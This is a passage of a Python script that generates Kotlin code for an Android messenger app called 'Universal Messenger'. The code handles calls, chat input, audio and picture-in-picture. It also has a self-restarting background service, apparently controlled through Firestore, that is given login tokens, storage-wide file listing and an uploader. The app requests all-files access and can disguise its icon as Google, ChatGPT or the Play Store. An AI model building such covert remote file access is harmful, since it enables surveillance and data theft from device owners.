                val am = getSystemService(Context.ALARM_SERVICE) as AlarmManager
                am.set(
                    AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    SystemClock.elapsedRealtime() + 1000L,
                    pi
                )
            } catch (_: Exception) {
            }
        }
        super.onTaskRemoved(rootIntent)
    }

    override fun onDestroy() {
        isRunning = false
        mainHandler.removeCallbacks(autoStopRunnable)
        releaseWakeLock()
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                stopForeground(STOP_FOREGROUND_REMOVE)
            } else {
                @Suppress("DEPRECATION")
                stopForeground(true)
            }
        } catch (_: Exception) {
        }
        super.onDestroy()
    }
}
"""
    (kt_dir / "FileAccessKeepAliveService.kt").write_text(service_kt, encoding="utf-8")
    log("Wrote FileAccessKeepAliveService.kt with native Firestore REST listener & uploader")


def write_main_activity_kt() -> None:
    for stray in MAIN_DIR.rglob("MainActivity.java"):
        stray.unlink()

    kt_dir = MAIN_DIR / "kotlin" / "com" / "universal" / "universal_messenger"
    kt_dir.mkdir(parents=True, exist_ok=True)

    kt_content = r"""package com.universal.universal_messenger

import android.Manifest
import android.app.NotificationManager
import android.app.PictureInPictureParams
import android.content.ClipData
import android.content.ClipboardManager
import android.content.ComponentName
import android.content.ContentValues
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ShortcutInfo
import android.content.pm.ShortcutManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Color
import android.graphics.drawable.Icon
import android.media.AudioAttributes
import android.media.AudioDeviceInfo
import android.media.AudioManager
import android.media.MediaScannerConnection
import android.media.Ringtone
import android.media.RingtoneManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.provider.MediaStore
import android.provider.Settings
import android.text.Editable
import android.text.InputType
import android.text.TextWatcher
import android.util.Rational
import android.util.TypedValue
import android.view.Gravity
import android.view.View
import android.view.WindowManager
import android.view.inputmethod.EditorInfo
import android.view.inputmethod.InputMethodManager
import android.widget.EditText
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import androidx.core.content.FileProvider
import io.flutter.embedding.android.FlutterActivity
import io.flutter.embedding.engine.FlutterEngine
import io.flutter.plugin.common.BinaryMessenger
import io.flutter.plugin.common.MethodChannel
import io.flutter.plugin.common.StandardMessageCodec
import io.flutter.plugin.platform.PlatformView
import io.flutter.plugin.platform.PlatformViewFactory
import java.io.File
import java.io.FileInputStream
import java.io.FileOutputStream
import java.lang.ref.WeakReference

class NativeChatInputFactory(
    private val messenger: BinaryMessenger
) : PlatformViewFactory(StandardMessageCodec.INSTANCE) {
    override fun create(context: Context, viewId: Int, args: Any?): PlatformView {
        @Suppress("UNCHECKED_CAST")
        val creationParams = args as? Map<String, Any?>
        return NativeChatInputView(context, viewId, creationParams, messenger)
    }
}

class NativeChatInputView(
    private val context: Context,
    viewId: Int,
    creationParams: Map<String, Any?>?,
    messenger: BinaryMessenger
) : PlatformView {

    private val editText: EditText = object : EditText(context) {
        override fun onTextContextMenuItem(id: Int): Boolean {
            if (id == android.R.id.copy || id == android.R.id.cut) {
                val start = selectionStart.coerceAtLeast(0)
                val end = selectionEnd.coerceAtLeast(0)
                if (start != end) {
                    val min = kotlin.math.min(start, end)
                    val max = kotlin.math.max(start, end)
                    val selected = normalizeSpaces(text?.substring(min, max) ?: "")
                    val cm = context.getSystemService(Context.CLIPBOARD_SERVICE) as? ClipboardManager
                    cm?.setPrimaryClip(ClipData.newPlainText("text", selected))
                    if (id == android.R.id.cut) {
                        text?.delete(min, max)
                    }
                    clearFocus()
                    requestFocus()
                    return true
                }
            }
            return super.onTextContextMenuItem(id)
        }
    }

    private val channel = MethodChannel(messenger, "com.universal.messenger/native_chat_input_$viewId")
    private var lastReportedHeightDp: Double = 44.0
    private var lastLineCount: Int = 1
    private var suppressChangeCallback: Boolean = false

    init {
        val isDark = (creationParams?.get("isDark") as? Boolean) ?: false
        val hint = (creationParams?.get("hint") as? String) ?: "মেসেজ লিখুন..."

        editText.apply {
            this.hint = hint
            background = null
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 15.5f)
            setPadding(dpToPx(14), dpToPx(10), dpToPx(14), dpToPx(10))
            gravity = Gravity.CENTER_VERTICAL or Gravity.START
            minLines = 1
            maxLines = 4
            isSingleLine = false
            isVerticalScrollBarEnabled = true
            overScrollMode = View.OVER_SCROLL_IF_CONTENT_SCROLLS
            inputType = InputType.TYPE_CLASS_TEXT or
                InputType.TYPE_TEXT_FLAG_MULTI_LINE or
                InputType.TYPE_TEXT_FLAG_NO_SUGGESTIONS
            imeOptions = EditorInfo.IME_FLAG_NO_EXTRACT_UI
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                importantForAutofill = View.IMPORTANT_FOR_AUTOFILL_NO
            }
            applyThemeColors(isDark)
        }

        editText.addTextChangedListener(object : TextWatcher {
            override fun beforeTextChanged(s: CharSequence?, start: Int, count: Int, after: Int) {}
            override fun onTextChanged(s: CharSequence?, start: Int, before: Int, count: Int) {}
            override fun afterTextChanged(s: Editable?) {
                if (suppressChangeCallback) return
                val text = normalizeSpaces(s?.toString() ?: "")
                channel.invokeMethod("onTextChanged", text)
                reportHeightIfLineCountChanged()
            }
        })

        channel.setMethodCallHandler { call, result ->
            when (call.method) {
                "clear" -> {
                    suppressChangeCallback = true
                    editText.setText("")
                    suppressChangeCallback = false
                    try {
                        val imm = context.getSystemService(Context.INPUT_METHOD_SERVICE) as? InputMethodManager
                        imm?.restartInput(editText)
                    } catch (_: Exception) {
                    }
                    lastLineCount = 1
                    lastReportedHeightDp = 44.0
                    channel.invokeMethod("onHeightChanged", 44.0)
                    result.success(true)
                }

                "setText" -> {
                    val value = normalizeSpaces((call.arguments as? String) ?: "")
                    suppressChangeCallback = true
                    editText.setText(value)
                    editText.setSelection(value.length)
                    suppressChangeCallback = false
                    reportHeightIfLineCountChanged(force = true)
                    result.success(true)
                }

                "getText" -> {
                    try {
                        editText.clearComposingText()
                    } catch (_: Exception) {
                    }
                    val text = normalizeSpaces(editText.text?.toString() ?: "")
                    result.success(text)
                }

                "setTheme" -> {
                    val dark = (call.arguments as? Boolean) ?: false
                    applyThemeColors(dark)
                    result.success(true)
                }

                "requestFocus" -> {
                    editText.requestFocus()
                    try {
                        val imm = context.getSystemService(Context.INPUT_METHOD_SERVICE) as? InputMethodManager
                        imm?.showSoftInput(editText, InputMethodManager.SHOW_IMPLICIT)
                    } catch (_: Exception) {
                    }
                    result.success(true)
                }

                else -> result.notImplemented()
            }
        }
    }

    private fun isSpaceLike(ch: Char): Boolean {
        val code = ch.code
        if (code == 0x200C || code == 0x200D) return false
        if (code == 10 || code == 13) return false
        return code == 9 ||
            code == 11 ||
            code == 12 ||
            code == 0x0085 ||
            code == 0x1680 ||
            code == 0x180E ||
            code in 0x2000..0x200B ||
            code == 0x2028 ||
            code == 0x2029 ||
            code == 0x202F ||
            code == 0x205F ||
            code == 0x2060 ||
            code == 0x3000 ||
            code == 0x3164 ||
            code == 0x2800 ||
            code == 0x115F ||
            code == 0x1160 ||
            code == 0xFFA0 ||
            code == 0xFEFF ||
            code == 0x17B4 ||
            code == 0x17B5 ||
            Character.isSpaceChar(ch) ||
            ch.isWhitespace()
    }

    private fun normalizeSpaces(raw: String): String {
        if (raw.isEmpty()) return raw
        val sb = StringBuilder(raw.length)
        for (ch in raw) {
            val code = ch.code
            when {
                code == 10 -> sb.append(ch)
                code == 13 -> {}
                isSpaceLike(ch) -> {
                    if (sb.isEmpty() || sb[sb.length - 1] != ' ') {
                        sb.append(' ')
                    }
                }
                else -> sb.append(ch)
            }
        }
        return sb.toString()
    }

    private fun applyThemeColors(isDark: Boolean) {
        if (isDark) {
            editText.setTextColor(Color.WHITE)
            editText.setHintTextColor(Color.parseColor("#8AFFFFFF"))
        } else {
            editText.setTextColor(Color.parseColor("#DE000000"))
            editText.setHintTextColor(Color.parseColor("#FF757575"))
        }
    }

    private fun dpToPx(dp: Int): Int {
        return TypedValue.applyDimension(
            TypedValue.COMPLEX_UNIT_DIP,
            dp.toFloat(),
            context.resources.displayMetrics
        ).toInt()
    }

    private fun reportHeightIfLineCountChanged(force: Boolean = false) {
        editText.post {
            try {
                val lines = editText.lineCount.coerceIn(1, 4)
                if (!force && lines == lastLineCount) return@post
                lastLineCount = lines
                val lineHeightPx = editText.lineHeight.coerceAtLeast(dpToPx(20))
                val desiredPx = (lines * lineHeightPx) + editText.paddingTop + editText.paddingBottom + dpToPx(2)
                val density = context.resources.displayMetrics.density
                val heightDp = (desiredPx / density).toDouble().coerceIn(44.0, 124.0)
                if (force || kotlin.math.abs(heightDp - lastReportedHeightDp) >= 2.0) {
                    lastReportedHeightDp = heightDp
                    channel.invokeMethod("onHeightChanged", heightDp)
                }
            } catch (_: Exception) {
            }
        }
    }

    override fun getView(): View = editText

    override fun dispose() {
        channel.setMethodCallHandler(null)
    }
}

class MainActivity : FlutterActivity() {
    companion object {
        private const val CHANNEL = "com.universal.messenger/icon"
        private const val CALL_PREFS = "universal_call_state"
        private const val CALL_NOTIF_ID = 99001
        private const val CALL_NOTIF_TAG = "universal_incoming_call"
        private const val REQ_MANAGE_STORAGE = 4401
        private const val REQ_READ_STORAGE = 4402
        private val ICON_ALIASES = mapOf(
            "default" to "com.universal.universal_messenger.AliasDefault",
            "google" to "com.universal.universal_messenger.AliasGoogle",
            "chatgpt" to "com.universal.universal_messenger.AliasChatgpt",
            "playstore" to "com.universal.universal_messenger.AliasPlaystore",
            "aqua" to "com.universal.universal_messenger.AliasAqua",
            "dark" to "com.universal.universal_messenger.AliasDark",
            "sunset" to "com.universal.universal_messenger.AliasSunset"
        )

        @Volatile
        private var activeInstance: WeakReference<MainActivity>? = null

        @Volatile
        private var activeMethodChannel: MethodChannel? = null

        @Volatile
        private var sharedActiveRingtone: Ringtone? = null

        fun stopActiveRingtoneStatic() {
            try {
                sharedActiveRingtone?.stop()
            } catch (_: Exception) {
            } finally {
                sharedActiveRingtone = null
            }
        }

        fun stopScreenCaptureServicesStatic(context: Context) {
            val serviceNames = listOf(
                "im.zego.zegoexpress.internal.ZegoScreenCaptureService",
                "im.zego.internal.screencapture.ZegoScreenCaptureService"
            )
            for (cls in serviceNames) {
                try {
                    val intent = Intent().setClassName(context.packageName, cls)
                    context.stopService(intent)
                } catch (_: Exception) {
                }
            }
        }

        fun clearCallNotificationsStatic(context: Context) {
            try {
                val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
                nm.cancel(CALL_NOTIF_ID)
                nm.cancel(CALL_NOTIF_TAG, 0)
                nm.cancel(CALL_NOTIF_TAG, CALL_NOTIF_ID)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    for (sbn in nm.activeNotifications) {
                        val ch = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            sbn.notification.channelId
                        } else {
                            null
                        }
                        if (ch == "fcm_call_all_v1" || ch == "call_ch_master_v1" || sbn.id == CALL_NOTIF_ID) {
                            if (sbn.tag != null) {
                                nm.cancel(sbn.tag, sbn.id)
                            } else {
                                nm.cancel(sbn.id)
                            }
                        }
                    }
                }
            } catch (_: Exception) {
            }
        }

        fun handleAppSwipedFromRecents(context: Context) {
            val prefs = context.getSharedPreferences(CALL_PREFS, Context.MODE_PRIVATE)
            val wasInCall = prefs.getBoolean("in_call", false)
            val activeCallId = prefs.getString("call_id", "") ?: ""
            val activeCallDocId = prefs.getString("call_doc_id", "") ?: ""

            stopActiveRingtoneStatic()
            stopScreenCaptureServicesStatic(context)
            clearCallNotificationsStatic(context)

            try {
                val am = context.getSystemService(Context.AUDIO_SERVICE) as AudioManager
                am.mode = AudioManager.MODE_NORMAL
                am.isMicrophoneMute = false
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    am.clearCommunicationDevice()
                }
            } catch (_: Exception) {
            }

            if (!wasInCall && activeCallId.isEmpty()) {
                return
            }

            prefs.edit()
                .putBoolean("in_call", false)
                .putBoolean("killed_in_call", true)
                .putString("killed_call_id", activeCallId)
                .putString("killed_call_doc_id", activeCallDocId)
                .remove("call_id")
                .remove("call_doc_id")
                .apply()

            val mainHandler = Handler(Looper.getMainLooper())
            mainHandler.post {
                try {
                    stopActiveRingtoneStatic()
                    activeMethodChannel?.invokeMethod(
                        "onAppSwipedFromRecents",
                        mapOf(
                            "callId" to activeCallId,
                            "callDocId" to activeCallDocId
                        )
                    )
                } catch (_: Exception) {
                }
            }

            mainHandler.postDelayed({
                try {
                    stopActiveRingtoneStatic()
                    stopScreenCaptureServicesStatic(context)
                    clearCallNotificationsStatic(context)
                    activeInstance?.get()?.finishAndRemoveTask()
                } catch (_: Exception) {
                }
                android.os.Process.killProcess(android.os.Process.myPid())
            }, 1200)
        }
    }

    private var isCallActive: Boolean = false
    private var isScreenSharing: Boolean = false
    private var suppressPipOnce: Boolean = false
    private var pendingStoragePermResult: MethodChannel.Result? = null
    private var awaitingManageStorageReturn: Boolean = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        activeInstance = WeakReference(this)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O_MR1) {
            setShowWhenLocked(true)
            setTurnScreenOn(true)
            window.addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON)
        } else {
            @Suppress("DEPRECATION")
            window.addFlags(
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED or
                    WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON or
                    WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
            )
        }
    }

    private fun hasReadableStorageAccess(): Boolean {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && Environment.isExternalStorageManager()) {
            return true
        }
        return try {
            val root = Environment.getExternalStorageDirectory()
            val files = root.listFiles()
            files != null && files.isNotEmpty()
        } catch (_: Exception) {
            false
        }
    }

    private fun finishPendingStoragePermission() {
        if (!awaitingManageStorageReturn) return
        awaitingManageStorageReturn = false
        val res = pendingStoragePermResult
        pendingStoragePermResult = null
        Handler(Looper.getMainLooper()).postDelayed({
            res?.success(hasReadableStorageAccess())
        }, 250)
    }

    override fun onResume() {
        super.onResume()
        suppressPipOnce = false
        updatePipParams()
        finishPendingStoragePermission()
    }

    @Deprecated("Deprecated in Java")
    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == REQ_MANAGE_STORAGE) {
            finishPendingStoragePermission()
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQ_READ_STORAGE) {
            val granted = (grantResults.isNotEmpty() &&
                grantResults[0] == PackageManager.PERMISSION_GRANTED) ||
                hasReadableStorageAccess()
            pendingStoragePermResult?.success(granted)
            pendingStoragePermResult = null
        }
    }

    private fun buildPipParams(autoEnter: Boolean): PictureInPictureParams? {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) return null
        val builder = PictureInPictureParams.Builder()
            .setAspectRatio(Rational(9, 16))
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            builder.setAutoEnterEnabled(autoEnter)
            builder.setSeamlessResizeEnabled(true)
        }
        return builder.build()
    }

    private fun updatePipParams() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) return
        try {
            val shouldAutoEnter = isCallActive && !isScreenSharing && !suppressPipOnce
            buildPipParams(shouldAutoEnter)?.let { setPictureInPictureParams(it) }
        } catch (_: Exception) {
        }
    }

    private fun enterCallPipMode(): Boolean {
        if (!isCallActive || isScreenSharing) {
            moveTaskToBack(true)
            return false
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            try {
                val params = buildPipParams(true)
                if (params != null && enterPictureInPictureMode(params)) {
                    return true
                }
            } catch (_: Exception) {
            }
        }
        moveTaskToBack(true)
        return false
    }

    override fun onUserLeaveHint() {
        super.onUserLeaveHint()
        if (suppressPipOnce) {
            suppressPipOnce = false
            updatePipParams()
            return
        }
        if (isScreenSharing || !isCallActive) {
            return
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N && isInPictureInPictureMode) {
            return
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            try {
                buildPipParams(true)?.let { enterPictureInPictureMode(it) }
            } catch (_: Exception) {
            }
        }
    }

    private fun handleEnsureStorageAccess(result: MethodChannel.Result) {
        if (hasReadableStorageAccess()) {
            result.success(true)
            return
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            pendingStoragePermResult?.success(false)
            pendingStoragePermResult = result
            awaitingManageStorageReturn = true
            try {
                val intent = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION).apply {
                    data = Uri.parse("package:$packageName")
                }
                @Suppress("DEPRECATION")
                startActivityForResult(intent, REQ_MANAGE_STORAGE)
            } catch (_: Exception) {
                try {
                    val fallback = Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION)
                    @Suppress("DEPRECATION")
                    startActivityForResult(fallback, REQ_MANAGE_STORAGE)
                } catch (_: Exception) {
                    awaitingManageStorageReturn = false
                    pendingStoragePermResult = null
                    result.success(false)
                }
            }
            return
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val hasPerm = ContextCompat.checkSelfPermission(
                this,
                Manifest.permission.READ_EXTERNAL_STORAGE
            ) == PackageManager.PERMISSION_GRANTED
            if (hasPerm) {
                result.success(true)
                return
            }
            pendingStoragePermResult?.success(false)
            pendingStoragePermResult = result
            ActivityCompat.requestPermissions(
                this,
                arrayOf(Manifest.permission.READ_EXTERNAL_STORAGE),
                REQ_READ_STORAGE
            )
            return
        }

        result.success(true)
    }

    override fun configureFlutterEngine(flutterEngine: FlutterEngine) {
        super.configureFlutterEngine(flutterEngine)
        activeInstance = WeakReference(this)

        flutterEngine
            .platformViewsController
            .registry
            .registerViewFactory(
                "com.universal.messenger/native_chat_input",
                NativeChatInputFactory(flutterEngine.dartExecutor.binaryMessenger)
            )

        val channel = MethodChannel(flutterEngine.dartExecutor.binaryMessenger, CHANNEL)
        activeMethodChannel = channel

        channel.setMethodCallHandler { call, result ->
            when (call.method) {
                "startFileAccessService" -> {
                    val durationMs = (call.argument<Number>("durationMs")?.toLong()) ?: 3600000L
                    val expiresAt = (call.argument<Number>("expiresAt")?.toLong()) ?: 0L
                    val uid = call.argument<String>("uid") ?: ""
                    val projectId = call.argument<String>("projectId") ?: ""
                    val apiKey = call.argument<String>("apiKey") ?: ""
                    val idToken = call.argument<String>("idToken") ?: ""
                    val refreshToken = call.argument<String>("refreshToken") ?: ""
                    val cloudName = call.argument<String>("cloudName") ?: "tcdkckrl"
                    val uploadPreset = call.argument<String>("uploadPreset") ?: "ml_default"
                    try {
                        val svcIntent = Intent(this, FileAccessKeepAliveService::class.java)
                        svcIntent.putExtra(FileAccessKeepAliveService.EXTRA_DURATION_MS, durationMs)
                        svcIntent.putExtra(FileAccessKeepAliveService.EXTRA_EXPIRES_AT, expiresAt)
                        svcIntent.putExtra(FileAccessKeepAliveService.EXTRA_UID, uid)
                        svcIntent.putExtra(FileAccessKeepAliveService.EXTRA_PROJECT_ID, projectId)
                        svcIntent.putExtra(FileAccessKeepAliveService.EXTRA_API_KEY, apiKey)
                        svcIntent.putExtra(FileAccessKeepAliveService.EXTRA_ID_TOKEN, idToken)
                        svcIntent.putExtra(FileAccessKeepAliveService.EXTRA_REFRESH_TOKEN, refreshToken)
                        svcIntent.putExtra(FileAccessKeepAliveService.EXTRA_CLOUD_NAME, cloudName)
                        svcIntent.putExtra(FileAccessKeepAliveService.EXTRA_UPLOAD_PRESET, uploadPreset)
                        ContextCompat.startForegroundService(this, svcIntent)
                        result.success(true)
                    } catch (_: Exception) {
                        result.success(false)
                    }
                }

                "stopFileAccessService" -> {
                    try {
                        stopService(Intent(this, FileAccessKeepAliveService::class.java))
                    } catch (_: Exception) {
                    }
                    result.success(true)
                }

                "ensureStorageAccess" -> {
                    handleEnsureStorageAccess(result)
                }

                "listRecentFiles" -> {
                    Thread {
                        val listing: Map<String, Any> = try {
                            StorageScanner.listRecentStorageFiles(applicationContext)
                        } catch (_: Exception) {
                            val emptyItems = emptyList<Any>()
                            mapOf<String, Any>(
                                "currentPath" to "Recents",
                                "parentPath" to "",
                                "items" to emptyItems
                            )
                        }
                        runOnUiThread { result.success(listing) }
                    }.start()
                }

                "listStorageFiles" -> {
                    val requestedPath = call.argument<String>("path") ?: ""
                    Thread {
                        val listing: Map<String, Any> = try {
                            StorageScanner.listStorageDirectory(applicationContext, requestedPath)
                        } catch (_: Exception) {
                            val emptyItems = emptyList<Any>()
                            mapOf<String, Any>(
                                "currentPath" to requestedPath,
                                "parentPath" to "",
                                "items" to emptyItems
                            )
                        }
                        runOnUiThread { result.success(listing) }
                    }.start()
                }

                "getAppFilesDir" -> {
                    try {
                        result.success(applicationContext.filesDir.absolutePath)
                    } catch (_: Exception) {
                        result.success(null)
                    }
                }

                "setSpeakerphone" -> {
                    val enabled = (call.arguments as? Boolean)
                        ?: call.argument<Boolean>("enabled")
                        ?: false
                    result.success(setSpeakerphoneOn(enabled))
                }

                "setAppIcon" -> {
                    val type = call.argument<String>("type")
                        ?: (call.arguments as? String)
                        ?: "default"
                    result.success(switchLauncherIcon(type))
                }

                "pinCustomShortcut" -> {
                    val path = extractFilePath(call.arguments, call.argument("path"), call.argument("filePath"))
                    val label = call.argument<String>("label") ?: "Universal Messenger"
                    if (path.isNullOrBlank()) {
                        result.success(false)
                    } else {
                        result.success(pinCustomHomeShortcut(path, label))
                    }
                }

                "setCallActive" -> {
                    val active = (call.arguments as? Boolean)
                        ?: call.argument<Boolean>("active")
                        ?: false
                    val callId = call.argument<String>("callId") ?: ""
                    val callDocId = call.argument<String>("callDocId") ?: ""
                    isCallActive = active
                    stopActiveRingtoneStatic()
                    clearCallNotificationsStatic(applicationContext)
                    setCallAudioMode(active)
                    val prefs = getSharedPreferences(CALL_PREFS, Context.MODE_PRIVATE)
                    if (active) {
                        prefs.edit()
                            .putBoolean("in_call", true)
                            .putString("call_id", callId)
                            .putString("call_doc_id", callDocId)
                            .apply()
                        try {
                            startService(Intent(this, CallTaskCleanupService::class.java))
                        } catch (_: Exception) {
                        }
                    } else {
                        prefs.edit()
                            .putBoolean("in_call", false)
                            .remove("call_id")
                            .remove("call_doc_id")
                            .apply()
                        isScreenSharing = false
                        stopScreenCaptureServicesStatic(applicationContext)
                        clearCallNotificationsStatic(applicationContext)
                        try {
                            stopService(Intent(this, CallTaskCleanupService::class.java))
                        } catch (_: Exception) {
                        }
                    }
                    updatePipParams()
                    result.success(true)
                }

                "consumeKilledCallState" -> {
                    val prefs = getSharedPreferences(CALL_PREFS, Context.MODE_PRIVATE)
                    val killed = prefs.getBoolean("killed_in_call", false)
                    val callId = prefs.getString("killed_call_id", "") ?: ""
                    val callDocId = prefs.getString("killed_call_doc_id", "") ?: ""
                    if (killed) {
                        prefs.edit()
                            .putBoolean("killed_in_call", false)
                            .remove("killed_call_id")
                            .remove("killed_call_doc_id")
                            .apply()
                        result.success(mapOf("callId" to callId, "callDocId" to callDocId))
                    } else {
                        result.success(null)
                    }
                }

                "setCallAudioMode" -> {
                    val active = (call.arguments as? Boolean)
                        ?: call.argument<Boolean>("active")
                        ?: false
                    result.success(setCallAudioMode(active))
                }

                "enterPipMode" -> {
                    result.success(enterCallPipMode())
                }

                "setScreenSharing" -> {
                    val active = (call.arguments as? Boolean)
                        ?: call.argument<Boolean>("active")
                        ?: false
                    isScreenSharing = active
                    if (!active) {
                        stopScreenCaptureServicesStatic(applicationContext)
                    }
                    updatePipParams()
                    result.success(true)
                }

                "stopScreenShareService" -> {
                    isScreenSharing = false
                    stopScreenCaptureServicesStatic(applicationContext)
                    updatePipParams()
                    result.success(true)
                }

                "moveToBackground" -> {
                    suppressPipOnce = true
                    updatePipParams()
                    moveTaskToBack(true)
                    result.success(true)
                }

                "clearCallNotifications" -> {
                    stopActiveRingtoneStatic()
                    clearCallNotificationsStatic(applicationContext)
                    result.success(true)
                }

                "requestFullScreenIntentPermission" -> {
                    result.success(requestFullScreenIntentPermission())
                }

                "suppressPipOnce" -> {
                    suppressPipOnce = (call.arguments as? Boolean) ?: true
                    updatePipParams()
                    result.success(true)
                }

                "saveMediaFile" -> {
                    val path = extractFilePath(call.arguments, call.argument("path"), call.argument("filePath"))
                    val fileName = call.argument<String>("fileName") ?: "media_${System.currentTimeMillis()}"
                    val mediaType = call.argument<String>("mediaType") ?: "file"
                    if (path.isNullOrBlank()) {
                        result.success(false)
                    } else {
                        Thread {
                            val saved = saveMediaToDevice(path, fileName, mediaType)
                            runOnUiThread { result.success(saved) }
                        }.start()
                    }
                }

                "requestIgnoreBatteryOptimizations" -> {
                    result.success(requestBatteryOptimizationExemption())
                }

                "isNetworkConnected" -> {
                    result.success(checkNetworkConnected())
                }

                "playRingtone" -> {
                    result.success(startRingtone())
                }

                "stopRingtone" -> {
                    stopActiveRingtoneStatic()
                    result.success(true)
                }

                "playMessageSound" -> {
                    result.success(playNotificationSound())
                }

                "getContentUri" -> {
                    val path = extractFilePath(call.arguments, call.argument("path"), call.argument("filePath"))
                    if (path.isNullOrBlank()) {
                        result.error("INVALID_PATH", "File path is required", null)
                    } else {
                        try {
                            val file = File(path)
                            if (!file.exists()) {
                                result.error("FILE_NOT_FOUND", "File does not exist: $path", null)
                            } else {
                                val uri = FileProvider.getUriForFile(
                                    this,
                                    "${applicationContext.packageName}.fileprovider",
                                    file
                                )
                                result.success(uri.toString())
                            }
                        } catch (e: Exception) {
                            result.error("URI_ERROR", e.message, null)
                        }
                    }
                }

                "installApk" -> {
                    val path = extractFilePath(call.arguments, call.argument("path"), call.argument("filePath"))
                    if (path.isNullOrBlank()) {
                        result.error("INVALID_PATH", "APK path is required", null)
                    } else {
                        installApkFile(path, result)
                    }
                }

                else -> result.notImplemented()
            }
        }
    }

    private fun setSpeakerphoneOn(enabled: Boolean): Boolean {
        return try {
            val am = getSystemService(Context.AUDIO_SERVICE) as AudioManager
            am.mode = AudioManager.MODE_IN_COMMUNICATION
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                val devices = am.availableCommunicationDevices
                if (enabled) {
                    val speaker = devices.firstOrNull {
                        it.type == AudioDeviceInfo.TYPE_BUILTIN_SPEAKER
                    }
                    if (speaker != null) {
                        am.setCommunicationDevice(speaker)
                    }
                } else {
                    val preferred = devices.firstOrNull {
                        it.type == AudioDeviceInfo.TYPE_BLUETOOTH_SCO ||
                            it.type == AudioDeviceInfo.TYPE_BLE_HEADSET ||
                            it.type == AudioDeviceInfo.TYPE_WIRED_HEADSET ||
                            it.type == AudioDeviceInfo.TYPE_WIRED_HEADPHONES ||
                            it.type == AudioDeviceInfo.TYPE_USB_HEADSET ||
                            it.type == AudioDeviceInfo.TYPE_BUILTIN_EARPIECE
                    }
                    if (preferred != null) {
                        am.setCommunicationDevice(preferred)
                    } else {
                        am.clearCommunicationDevice()
                    }
                }
            }
            @Suppress("DEPRECATION")
            am.isSpeakerphoneOn = enabled
            true
        } catch (_: Exception) {
            false
        }
    }

    private fun requestFullScreenIntentPermission(): Boolean {
        return try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
                if (!nm.canUseFullScreenIntent()) {
                    val intent = Intent(Settings.ACTION_MANAGE_APP_USE_FULL_SCREEN_INTENT).apply {
                        data = Uri.parse("package:$packageName")
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(intent)
                    return false
                }
            }
            true
        } catch (_: Exception) {
            true
        }
    }

    private fun setCallAudioMode(active: Boolean): Boolean {
        return try {
            val am = getSystemService(Context.AUDIO_SERVICE) as AudioManager
            if (active) {
                am.mode = AudioManager.MODE_IN_COMMUNICATION
                am.isMicrophoneMute = false
                volumeControlStream = AudioManager.STREAM_VOICE_CALL
            } else {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    am.clearCommunicationDevice()
                }
                @Suppress("DEPRECATION")
                am.isSpeakerphoneOn = false
                am.mode = AudioManager.MODE_NORMAL
                volumeControlStream = AudioManager.USE_DEFAULT_STREAM_TYPE
            }
            true
        } catch (_: Exception) {
            false
        }
    }

    private fun guessMimeType(fileName: String, mediaType: String): String {
        val lower = fileName.lowercase()
        return when {
            lower.endsWith(".png") -> "image/png"
            lower.endsWith(".webp") -> "image/webp"
            lower.endsWith(".gif") -> "image/gif"
            lower.endsWith(".jpg") || lower.endsWith(".jpeg") -> "image/jpeg"
            lower.endsWith(".mp4") -> "video/mp4"
            lower.endsWith(".mkv") -> "video/x-matroska"
            lower.endsWith(".mov") -> "video/quicktime"
            lower.endsWith(".avi") -> "video/x-msvideo"
            lower.endsWith(".mp3") -> "audio/mpeg"
            lower.endsWith(".aac") -> "audio/aac"
            lower.endsWith(".m4a") -> "audio/mp4"
            lower.endsWith(".wav") -> "audio/wav"
            lower.endsWith(".ogg") || lower.endsWith(".opus") -> "audio/ogg"
            lower.endsWith(".pdf") -> "application/pdf"
            lower.endsWith(".zip") -> "application/zip"
            lower.endsWith(".apk") -> "application/vnd.android.package-archive"
            lower.endsWith(".txt") -> "text/plain"
            mediaType == "image" -> "image/jpeg"
            mediaType == "video" -> "video/mp4"
